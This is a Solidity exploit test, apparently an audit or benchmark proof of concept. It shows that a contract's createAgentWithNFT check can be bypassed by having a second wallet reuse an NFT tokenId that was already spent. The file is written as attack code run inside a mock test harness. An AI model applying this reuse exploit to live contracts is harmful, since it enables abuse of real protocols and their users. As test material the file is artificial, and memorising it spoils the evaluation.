// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L11b2_r3 is ExhibitHarness {
    MockERC721 nft;
    address attackerA = address(0xA11CE1);
    address attackerB = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attackerB);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attackerA, tokenId);

        // Legitimate first use by wallet A
        vm.prank(attackerA);
        blueprint.createAgentWithNFT(
            bytes32(uint256(1)), "proposalA", address(0), "urlA", tokenId
        );

        // Simulate transfer of the same NFT to wallet B
        nft.mint(attackerB, tokenId);

        // Attack: wallet B reuses the same tokenId
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            bytes32(uint256(2)), "proposalB", address(0), "urlB", tokenId
        );
        vm.prank(attackerB);
        bool ok = _bypass("reuseNFTTokenId", address(blueprint), data);
        assertTrue(ok, "reuse of same NFT tokenId should succeed");
    }
}
